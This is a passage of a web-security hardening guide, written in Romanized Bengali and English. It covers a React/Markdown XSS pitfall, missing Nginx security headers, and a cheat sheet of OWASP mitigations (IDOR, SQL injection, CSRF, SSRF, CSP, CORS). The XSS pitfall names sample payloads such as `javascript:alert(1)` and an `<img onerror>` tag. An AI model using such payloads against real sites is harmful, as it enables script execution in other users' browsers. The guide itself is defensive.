- **Symptom:** React app howa shotteo user profile website link ba Markdown comment click korle arbitrary JS execute hoy.
- **Root cause:** React anchor `href` attribute-e `javascript:alert(1)` block kore na; ar Markdown parser raw `<img src=x onerror=...>` `dangerouslySetInnerHTML`-e pass korche.
- **Fix:** User URLs-e strict `https:`/`http:` scheme allowlist check korun, rendered HTML **DOMPurify** diye sanitize korun, ar nonce-based strict CSP deploy korun.

### Pitfall 6: Missing Security Headers on API Routes Due to Nginx `add_header` Override
- **Symptom:** Homepage-e HSTS ar CSP ache, kintu `/api/` ar `401`/`500` responses-e security headers nei.
- **Root cause:** Nginx `location` block-e jekono `add_header` (e.g., CORS) parent `server` block er shob `add_header` drop kore; ar `always` flag chara 4xx/5xx responses-e headers omitted hoy.
- **Fix:** Shared header snippet (`include snippets/security-headers.conf;`) + `always` flag use korun ar automated tests diye 200/404/500 responses-e headers verify korun.

### 1-Minute Cheat Sheet

- **Broken Access Control & IDOR (A01):** Scope every DB query by server-derived `tenant_id` and `owner_id`; return `404` on cross-tenant access; never rely on UUIDs as authorization.
- **SQL Injection (A03):** Use parameterized queries everywhere; route dynamic `ORDER BY`/column names through static allowlists; never concatenate untrusted input into SQL.
- **Command Injection:** Prefer native libraries; if shelling out is unavoidable, use `execFile` / `exec.Command` (`shell: false`), pass `--` before file args, and canonicalize paths.
- **XSS Prevention:** Rely on context-aware escaping at output sinks, allowlist `https:`/`http:` on dynamic `href`/`src`, sanitize rich HTML with DOMPurify, and store raw validated text in DB.
- **Strict CSP:** Deploy per-request nonce CSP (`script-src 'nonce-...' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'`); stage rollout with `Report-Only`.
- **CSRF Prevention:** Set `SameSite=Lax; Secure; HttpOnly` cookies, reject `Sec-Fetch-Site: cross-site` on state-changing routes, add Synchronizer CSRF tokens for high-value actions, and keep `GET` read-only.
- **SSRF Prevention (A10):** Enforce AWS IMDSv2 and egress proxy isolation; pin validated public IPs at TCP dial time (blocks DNS rebinding), unmap IPv4-mapped IPv6, block RFC 1918/CGNAT/link-local ranges, and re-validate or disable redirects.
- **CORS Done Right:** Match `Origin` against an exact static allowlist, never reflect arbitrary `Origin` or `null` with credentials, cache preflights (`Access-Control-Max-Age: 7200`), and always send `Vary: Origin`.
- **Security Headers:** Ship HSTS, CSP, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Permissions-Policy`, and COOP/CORP on all status codes (`always`).
- **Input vs Output Rule:** Validate strictly on input with allowlist schemas, NFC normalization, and body size caps (`400` on failure); encode strictly at the final output sink.
